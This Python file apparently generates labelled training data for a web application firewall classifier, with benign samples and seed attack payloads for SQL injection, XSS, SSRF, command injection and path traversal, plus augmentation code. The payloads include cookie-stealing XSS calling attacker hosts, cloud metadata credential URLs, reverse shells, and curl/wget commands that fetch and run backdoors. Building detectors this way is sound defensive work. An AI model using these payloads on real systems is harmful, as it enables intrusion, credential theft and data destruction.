"""
ZoroWAF - Multi-Class Security Training Dataset Generator
Generates curated & augmented training data across 6 classes:
- BENIGN (Normal web traffic, tricky hard-negatives, JSON, code prose)
- SQLI (SQL Injection variations & obfuscations)
- XSS (Cross-Site Scripting variations)
- SSRF (Server-Side Request Forgery variations)
- CMDI (OS Command Injection variations)
- PATH_TRAVERSAL (Directory Traversal & Local File Inclusion)
"""
import random
from typing import List, Tuple

BENIGN_SAMPLES = [
    # Search & standard queries
    "apple iphone 15 pro max 256gb",
    "best mechanical keyboard for coding",
    "how to implement jwt authentication in fastapi",
    "machine learning tutorial for beginners",
    "data structures and algorithms roadmap",
    "weather forecast new york tomorrow",
    "nike air force 1 white size 10",
    "order tracking number AB92817294US",
    "filter by price: min=50&max=200&category=books",
    "search?q=machine+learning+papers&year=2024",
    # Hard negatives (SQL/XSS-like words in benign English prose)
    "SELECT category from navigation bar",
    "what is the difference between sql and nosql?",
    "learn how to prevent cross-site scripting attacks",
    "how to optimize select queries in postgresql",
    "union of two sets in python mathematics",
    "where can i find internal documentation?",
    "drop off package at fedex location",
    "update profile picture and bio settings",
    # User profiles, apostrophes & form submissions
    "John Doe",
    "O'Connor",
    "O'Reilly Media Programming Books",
    "Mary-Jane Watson",
    "Dr. Robert Smith, Ph.D.",
    "john.doe@example.com",
    "support+urgent@techcompany.io",
    "Suite 400, 742 Evergreen Terrace, Springfield, OR 97477",
    "+1 (555) 234-5678",
    "Software Engineer with 4 years experience in Python and Go.",
    "User updated profile status to: Working on exciting project!",
    "Welcome to our platform! Please read the terms of service.",
    # Technical & JSON fragments
    '{"status": "success", "code": 200, "data": {"items": [1, 2, 3]}}',
    '{"username": "dev_alex", "theme": "system", "email_alerts": true}',
    '{"query": "products", "filter": {"active": true, "stock_gt": 0}}',
    '{"id": "usr_99a8b7c6", "role": "editor", "assigned_tickets": [101, 104]}',
    "application/json; charset=utf-8",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    # External safe URLs & API paths
    "https://example.com/checkout/summary",
    "https://github.com/torvalds/linux",
    "https://api.github.com/repos/fastapi/fastapi",
    "https://docs.python.org/3/library/urllib.parse.html",
    "/api/v2/products?limit=25&offset=50&sort=created_at:desc",
    "/static/css/main.min.css?v=3.2.1",
    "/images/avatars/user_1029.png",
    "/search",
    "/profile",
    "/login",
    "/comments",
    "/fetch_preview",
    # Normal math and benign expressions
    "total = price * quantity + tax",
    "x > 10 and y < 20",
    "100% pure cotton t-shirt size medium",
    "C++ and Python software architecture",
    "git commit -m Fixed typo in login controller",
    "version 1.4.2-beta released",
]

SQLI_SAMPLES = [
    "' OR '1'='1",
    "' OR 1=1 --",
    "admin' --",
    "admin' #",
    "' or 1=1#",
    "' or 'a'='a",
    "') or ('a'='a",
    '1" or "1"="1',
    "1 or 1=1",
    "1' OR '1'='1' /*",
    "' UNION SELECT null, null, null--",
    "' UNION SELECT 1, version(), user(), database()--",
    "' UNION SELECT null, username, password FROM users--",
    "-1 UNION SELECT 1, table_name FROM information_schema.tables--",
    "1 UNION ALL SELECT 1,2,3,4,5,6,schema_name FROM information_schema.schemata--",
    "') UNION SELECT column_name FROM information_schema.columns WHERE table_name='users'--",
    "1' AND (SELECT 1 FROM (SELECT(SLEEP(5)))a)--",
    "'; WAITFOR DELAY '0:0:5'--",
    "1' AND pg_sleep(5)--",
    "1; SELECT pg_sleep(5);",
    "1' OR (SELECT*FROM(SELECT(SLEEP(10)))a)--",
    "1' AND (SELECT 2222 FROM (SELECT(BENCHMARK(5000000,MD5(0x41))))a)--",
    "1; DROP TABLE users;--",
    "1'; EXEC xp_cmdshell('whoami');--",
    "1'; TRUNCATE TABLE logs;--",
    "1; INSERT INTO admins (username, password) VALUES ('hacker', 'pwned');--",
    "1' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version()), 0x7e))--",
    "1' AND UPDATEXML(1, CONCAT(0x7e, (SELECT user())), 1)--",
    "1'/**/OR/**/1=1/**/--",
    "1' /*!50000UNION*/ /*!50000SELECT*/ 1,2,3--",
    "admin' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>80--",
    "1' HAVING 1=1--",
    "1' ORDER BY 10--",
]

XSS_SAMPLES = [
    "<script>alert('XSS')</script>",
    "<script>alert(document.cookie)</script>",
    "<script src='http://evil.com/payload.js'></script>",
    "<script>fetch('http://attacker.com/steal?c='+document.cookie)</script>",
    "<script>eval(atob('YWxlcnQoMSk='))</script>",
    "<img src=x onerror=alert(1)>",
    "<img src='invalid' onerror='prompt(document.domain)'>",
    "<svg onload=alert('XSS')>",
    "<svg/onload=confirm(1)>",
    "<body onload=alert('Pwned')>",
    "<iframe src='javascript:alert(1)'></iframe>",
    "<details open ontoggle=alert(1)>",
    "<input autofocus onfocus=alert(1)>",
    "<video><source onerror='javascript:alert(1)'></video>",
    "\"><script>alert(1)</script>",
    "';alert('XSS');//",
    "\" onmouseover=\"alert('XSS')\" \"",
    "test\"><svg/onload=alert`1`>",
    "<a href='javascript:alert(1)'>Click here</a>",
    "<a href=\"javascript:void(fetch('http://evil.site/?key='+localStorage.getItem('token')))\">Link</a>",
    "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    "{{constructor.constructor('alert(1)')()}}",
    "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>",
    "<object data='javascript:alert(1)'>",
    "<svg onload=fetch('http://attacker.com/?c='+document.cookie)>",
]

SSRF_SAMPLES = [
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://169.254.169.254/latest/user-data",
    "http://169.254.169.254/computeMetadata/v1/",
    "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
    "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
    "http://127.0.0.1:8080/admin",
    "http://localhost:3000/api/internal",
    "http://0.0.0.0:6379/",
    "http://127.0.0.1:22",
    "http://[::1]:8080/metrics",
    "http://localhost:9200/_cat/indices",
    "http://0x7f.0.0.1:8000/internal",
    "http://2130706433:80/secret",
    "http://017700000001:8080/",
    "http://127.1:80/",
    "http://[::ffff:127.0.0.1]:8080/admin",
    "file:///etc/passwd",
    "file:///c:/windows/win.ini",
    "file:///etc/shadow",
    "file:///proc/self/environ",
    "gopher://127.0.0.1:6379/_flushall",
    "dict://127.0.0.1:11211/stat",
    "sftp://127.0.0.1:22",
    "http://10.0.0.1:8080/api/config",
    "http://192.168.1.1/admin.html",
    "http://172.16.0.2:5000/internal/keys",
    "http://10.244.0.5:8080/v1/metrics",
    "http://consul.internal:8500/v1/kv/",
]

CMDI_SAMPLES = [
    "; cat /etc/passwd",
    "; ls -la /root",
    "| whoami",
    "| id",
    "&& cat /etc/shadow",
    "|| uname -a",
    "$(whoami)",
    "$(curl http://attacker.com/shell.sh | sh)",
    "`id`",
    "`cat /etc/passwd`",
    "127.0.0.1; ping -c 4 attacker.com",
    "test && /bin/bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
    "hello | nc -e /bin/sh 10.0.0.1 9001",
    "; python3 -c 'import os; os.system(\"id\")'",
    "& cmd.exe /c whoami",
    "| powershell.exe -Command Get-Process",
    "; wget http://evil.com/backdoor -O /tmp/b && chmod +x /tmp/b",
    "foo; rm -rf /tmp/test",
]

PATH_TRAVERSAL_SAMPLES = [
    "../../../../etc/passwd",
    "../../../etc/shadow",
    "../../../../../etc/hosts",
    "..\\..\\..\\..\\windows\\win.ini",
    "..\\..\\..\\boot.ini",
    "....//....//....//etc/passwd",
    "..../..../..../etc/shadow",
    "/var/www/html/../../../../etc/passwd",
    "../../../../proc/self/environ",
    "../../../../c:/windows/win.ini",
    "/static/../../../etc/passwd",
    "../../../../app/.env",
    "../../../config/database.yml",
    "../../.git/config",
    "../../../windows/system32/drivers/etc/hosts",
]


def generate_augmented_dataset(target_count_per_class: int = 600) -> Tuple[List[str], List[str]]:
    """
    Augments base seeds across 6 classes with realistic mutations, casing,
    and parameter wrappers. Returns (texts, labels).
    """
    random.seed(42)
    texts: List[str] = []
    labels: List[str] = []

    def _add_class(samples: List[str], label: str, mutator):
        for s in samples:
            texts.append(s)
            labels.append(label)
        count = len(samples)
        while count < target_count_per_class:
            base = random.choice(samples)
            texts.append(mutator(base))
            labels.append(label)
            count += 1

    benign_params = ["user", "id", "search", "category", "lang", "redirect_to", "email", "address"]
    _add_class(
        BENIGN_SAMPLES,
        "BENIGN",
        lambda base: random.choice([
            f"{random.choice(benign_params)}={base}",
            f'{{"{random.choice(benign_params)}": "{base}"}}',
            f"/view/{random.randint(100, 99999)}?detail={base.replace(' ', '+')}",
            f"{base} {random.randint(1, 1000)}",
            f"Note: {base}",
        ]),
    )

    _add_class(
        SQLI_SAMPLES,
        "SQLI",
        lambda base: random.choice([
            f"id={base}",
            f"username=admin&pass={base}",
            f'{{"filter": "{base}"}}',
            f"/api/v1/users/{base}",
            base.upper() if random.random() > 0.5 else base.lower(),
            base.replace(" ", "/**/") if " " in base else f"{base} --",
            f"10 {base}",
        ]),
    )

    _add_class(
        XSS_SAMPLES,
        "XSS",
        lambda base: random.choice([
            f"q={base}",
            f"comment={base}&author=Anonymous",
            f'{{"html_content": "{base}"}}',
            f"<b>Hello</b>{base}",
            f'value="{base}"',
            base.replace("alert", "confirm") if "alert" in base else f"<p>{base}</p>",
            f"{base}<!-- test -->",
        ]),
    )

    ssrf_params = ["url", "target", "webhook", "fetch_url", "avatar_url", "proxy", "uri", "image_src"]
    _add_class(
        SSRF_SAMPLES,
        "SSRF",
        lambda base: random.choice([
            f"{random.choice(ssrf_params)}={base}",
            f'{{"callback_url": "{base}"}}',
            f"/proxy?url={base}",
            f"preview_url={base}&format=png",
            base.replace("http://", "https://") if base.startswith("http://") else base,
            f"{base}?token={random.randint(1000, 9999)}",
        ]),
    )

    cmd_params = ["host", "ip", "cmd", "filename", "target", "domain"]
    _add_class(
        CMDI_SAMPLES,
        "CMDI",
        lambda base: random.choice([
            f"{random.choice(cmd_params)}=127.0.0.1{base}",
            f'{{"host": "google.com {base}"}}',
            f"ping_target=8.8.8.8 {base}",
            f"export_{random.randint(1, 99)}.txt{base}",
            f"{base} #",
        ]),
    )

    lfi_params = ["file", "path", "template", "page", "doc", "include"]
    _add_class(
        PATH_TRAVERSAL_SAMPLES,
        "PATH_TRAVERSAL",
        lambda base: random.choice([
            f"{random.choice(lfi_params)}={base}",
            f'{{"file_path": "{base}"}}',
            f"/download?file={base}",
            f"{base}%00.png",
            f"/assets/{base}",
        ]),
    )

    return texts, labels
